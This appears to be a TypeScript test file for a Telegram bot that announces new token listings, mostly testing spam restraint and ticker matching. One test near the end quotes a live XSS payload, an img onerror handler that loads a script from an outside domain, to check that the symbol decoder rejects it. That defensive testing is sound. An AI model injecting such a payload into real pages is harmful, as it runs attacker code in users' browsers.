/// Tests for the new pair / listing alert, and they are almost all about
/// RESTRAINT.
///
/// 🔴 THE CHAIN UNDER THIS CHECK CREATES 668 POOLS A DAY. Measured on
/// 2026-09-15: 298 new pools across 10.7 hours, 193 Uniswap V3 and 105 V4. Every
/// failure mode here ends with the operator muting the bot, so the assertions
/// are mostly about what must NOT be announced: an unmatched pair, a listing
/// older than the window, and above all the same listing twice.
import assert from "node:assert/strict";
import {beforeEach, describe, it} from "node:test";

import {ANNOUNCE_MINUTES, LOUD_CAP, otherSides, shouldAnnounce, type Listing} from "./listings";
import {LISTING_WINDOW_MINUTES} from "../config";
import {noteFirstSeen, peekFirstSeen, resetSeen} from "../alerts/seen";
import {diff, formatBroke, resetAlertState} from "../alerts/telegram";
import type {Check, Snapshot} from "../types";
import {decodeSymbol, matchSymbol, QUOTE_ASSET} from "../watchlist";

beforeEach(() => resetSeen());

const listing = (over: Partial<Listing> = {}): Listing => ({
  id: "v3:0xabc:1:0xtoken",
  venue: "v3",
  pair: "0x1111111111111111111111111111111111111111",
  token: "0x2222222222222222222222222222222222222222",
  symbol: "SPY",
  tickers: ["SPY"],
  blockNumber: 1n,
  ageMinutes: 1,
  ...over,
});

const NOW = 1_700_000_000_000;

describe("what is worth announcing", () => {
  it("announces a fresh watchlist match", () => {
    assert.equal(shouldAnnounce(listing(), NOW, NOW), true);
  });

  it("says nothing about a pair that matches nothing", () => {
    // The firehose. 668 pools a day, almost all memecoins, and an alert on any
    // new pair would fire every two minutes and be muted within the hour.
    assert.equal(shouldAnnounce(listing({tickers: [], symbol: "SPYCAT"}), NOW, NOW), false);
  });

  it("never announces a listing older than the discovery window", () => {
    // This is the primary anti-spam guard and it holds with no stored state at
    // all: a cold start can re-announce at most one window, never the chain.
    const old = listing({ageMinutes: LISTING_WINDOW_MINUTES + 1});
    assert.equal(shouldAnnounce(old, NOW, NOW), false);
  });

  it("goes quiet once the announce period has passed, even inside the window", () => {
    const firstSeen = NOW - (ANNOUNCE_MINUTES + 1) * 60_000;
    assert.equal(shouldAnnounce(listing({ageMinutes: 30}), firstSeen, NOW), false);
  });

  it("stays loud long enough for the two-tick damping to fire", () => {
    // telegram.ts needs the row loud on TWO consecutive five minute ticks before
    // it sends anything. An announce period shorter than that would mean the
    // alert is computed, suppressed, and never delivered at all.
    assert.ok(ANNOUNCE_MINUTES > 10, "must exceed two alert ticks");
    assert.ok(
      ANNOUNCE_MINUTES < LISTING_WINDOW_MINUTES,
      "must expire before the window, or a late restart re-announces"
    );
    const firstSeen = NOW - 11 * 60_000;
    assert.equal(shouldAnnounce(listing({ageMinutes: 12}), firstSeen, NOW), true);
  });

  it("A RESTART DOES NOT RE-ANNOUNCE: first-seen is remembered, not recomputed", () => {
    // The whole point of storing a timestamp rather than a flag. A process that
    // restarts 25 minutes into a listing's life reloads its ORIGINAL first-seen
    // time, finds the announce period already expired, and stays quiet. Had it
    // reset first-seen to "now", every restart would re-announce the window.
    const originalFirstSeen = NOW - 25 * 60_000;
    assert.equal(shouldAnnounce(listing({ageMinutes: 25}), originalFirstSeen, NOW), false);
  });

  it("an unseen listing with no recorded first sighting is not announced", () => {
    assert.equal(shouldAnnounce(listing(), undefined, NOW), false);
  });
});

describe("a listing going quiet is not a recovery", () => {
  it("does not let telegram announce a listing and then 'recover' it", () => {
    // `diff` sends a "fixed" message for any row it announced that stops being
    // loud. A listing stops being loud the moment its announce period expires,
    // so without marking the row quiet the bot would follow "New listing: SPY"
    // with "Argus: recovered - New listing: SPY". Nothing broke and nothing
    // recovered. This asserts the whole path through the real alert machinery.
    resetAlertState();
    const row = (loud: boolean): Check => ({
      id: "listing-v3:0xabc:1:0xtoken",
      label: "New listing: SPY",
      group: "quotes",
      level: loud ? "alert" : "ok",
      quiet: !loud,
      value: "SPY on V3",
      detail: "d",
      atMs: 0,
    });
    const snap = (checks: Check[]): Snapshot => ({checks, fatal: null, startedMs: 0, finishedMs: 1});

    diff(snap([row(true)]));
    const second = diff(snap([row(true)]));
    assert.equal(second.broke.length, 1, "two loud ticks must announce it once");

    // The announce period expires. The row stays on the panel, quiet.
    const third = diff(snap([row(false)]));
    assert.equal(third.fixed.length, 0, "a listing going quiet must not read as a recovery");
    assert.equal(third.broke.length, 0);

    // And it must never be announced a second time.
    const fourth = diff(snap([row(true)]));
    assert.equal(fourth.broke.length, 0, "never announced twice");
  });
});

describe("a burst of matches must still be deliverable", () => {
  it("a full tick of listings fits inside Telegram's 4096 byte message limit", () => {
    // formatBroke concatenates EVERY loud row into one message and Telegram
    // refuses anything over 4096 bytes with a 400. send() does not act on the
    // failure and the ids are already recorded, so an oversized message is never
    // retried: a coordinated ticker-spam run would deliver nothing at all, for
    // exactly the event this check exists to catch. LOUD_CAP is what bounds it,
    // so the bound has to be asserted against the real formatter.
    const changes = Array.from({length: LOUD_CAP}, (_, i) => ({
      check: {
        id: `listing-v3:0xaaaaaaaa${i}:${i}:0xbbbb${i}`,
        label: `New listing: GOOGL`,
        group: "quotes" as const,
        level: "alert" as const,
        value: "GOOGL on V3",
        detail:
          `Paired 3m ago, matching watchlist GOOGL via the provisional alias CIRCLE. ` +
          `Token 0x2ba0f44bdfc17fba30eda9cdbecb908ca45b043b. ` +
          `PoolId 0x609a7946f11fca6800ad65e58cff4df431bab6faa901926e0d4f57f56621e299. ` +
          `Verify the contract before trusting the name.`,
        atMs: 0,
      },
      from: null,
      to: "alert" as const,
    }));
    const text = formatBroke(changes, "https://ark-admin-production.up.railway.app");
    assert.ok(
      Buffer.byteLength(text, "utf8") < 4096,
      `a full tick formatted to ${Buffer.byteLength(text, "utf8")} bytes, which Telegram would refuse`
    );
  });

  it("the cap is small enough to leave real headroom", () => {
    assert.ok(LOUD_CAP <= 5, "more than five rows crowds the 4096 byte limit");
    assert.ok(LOUD_CAP >= 1);
  });

  it("does not start the clock on a listing it cannot announce this tick", () => {
    // Starting a listing's clock is a commitment: a clock that starts on a row
    // that is never announced expires unannounced and the listing is lost. So
    // the overflow beyond the budget must remain UNCLOCKED and wait for the next
    // tick, rather than quietly burning its announce period in a queue.
    const ids = Array.from({length: 9}, (_, i) => `listing-${i}`);
    const budgeted = ids.slice(0, LOUD_CAP);
    noteFirstSeen(budgeted, NOW);

    const clocked = peekFirstSeen(ids);
    assert.equal(clocked.size, LOUD_CAP, "only the budgeted listings may be clocked");
    for (const id of ids.slice(LOUD_CAP)) {
      assert.equal(clocked.get(id), undefined, `${id} must still be unclocked`);
    }

    // Next tick, the queue drains and those get their own clock.
    const later = NOW + 5 * 60_000;
    noteFirstSeen(ids.slice(LOUD_CAP), later);
    assert.equal(peekFirstSeen(ids).get(ids[LOUD_CAP]), later);
    assert.equal(peekFirstSeen(ids).get(ids[0]), NOW, "already-clocked must not move");
  });
});

describe("which side of the pair to name", () => {
  it("drops the quote asset, because USDC is one side of nearly every pool", () => {
    const token = "0x2222222222222222222222222222222222222222" as const;
    assert.deepEqual(otherSides(QUOTE_ASSET, token), [token]);
    assert.deepEqual(otherSides(token, QUOTE_ASSET), [token]);
  });

  it("keeps both sides when neither is the quote asset", () => {
    const a = "0x2222222222222222222222222222222222222222" as const;
    const b = "0x3333333333333333333333333333333333333333" as const;
    assert.deepEqual(otherSides(a, b), [a, b]);
  });
});

describe("matching a ticker", () => {
  it("matches the watchlist tickers and the monitor's provisional aliases", () => {
    assert.deepEqual(matchSymbol("SPY"), ["SPY"]);
    assert.deepEqual(matchSymbol("$NVDA"), ["NVDA"]);
    assert.deepEqual(matchSymbol("APPL"), ["AAPL"], "the monitor's provisional alias");
    assert.deepEqual(matchSymbol("CIRCLE"), ["CRCL"]);
  });

  it("catches the wrapped and lookalike spellings", () => {
    // bCRCL was live on Arc during the scan that justified this check, and the
    // monitor's rule already covers this shape.
    assert.deepEqual(matchSymbol("XSPY"), ["SPY"]);
    assert.deepEqual(matchSymbol("SPYX"), ["SPY"]);
    assert.deepEqual(matchSymbol("C.R.C.L"), ["CRCL"]);
  });

  it("does not match a memecoin that merely starts with a ticker", () => {
    // Real symbols seen on Arc in the same scan. Matching these would make the
    // alert useless within a day.
    for (const s of ["SPYCAT", "ARCHSTONKS", "STONKIFY", "COINBASE"]) {
      assert.deepEqual(matchSymbol(s), [], s);
    }
  });

  it("does not treat USDC as a listing, since it is one side of nearly every pool", () => {
    assert.deepEqual(matchSymbol("USDC"), []);
  });
});

describe("hostile token symbols", () => {
  it("REJECTS the XSS payload that is live on Arc right now", () => {
    // Not hypothetical. Two contracts returned exactly this from `symbol()` in
    // the 2026-09-15 scan of 274 tokens.
    const payload =
      `<img src=x onerror="var s=document.createElement('script');` +
      `s.src='//brokex.my/co';document.body.appendChild(s)">`;
    assert.equal(decodeSymbol(payload), null);
    assert.deepEqual(matchSymbol(decodeSymbol(payload)), []);
  });

  it("rejects control characters and invisible formatting", () => {
    assert.equal(decodeSymbol("SP Y"), null);
    assert.equal(decodeSymbol("SP​Y"), null, "zero width space hides a lookalike");
    assert.equal(decodeSymbol("‮SPY"), null, "bidi override");
  });

  it("rejects an over-long symbol rather than carrying it into an alert", () => {
    assert.equal(decodeSymbol("A".repeat(65)), null);
    assert.equal(decodeSymbol(""), null);
    assert.equal(decodeSymbol(undefined), null);
  });

  it("still accepts an ordinary ticker", () => {
    assert.equal(decodeSymbol("SPY"), "SPY");
    assert.equal(decodeSymbol("  EURC  "), "EURC");
  });
});
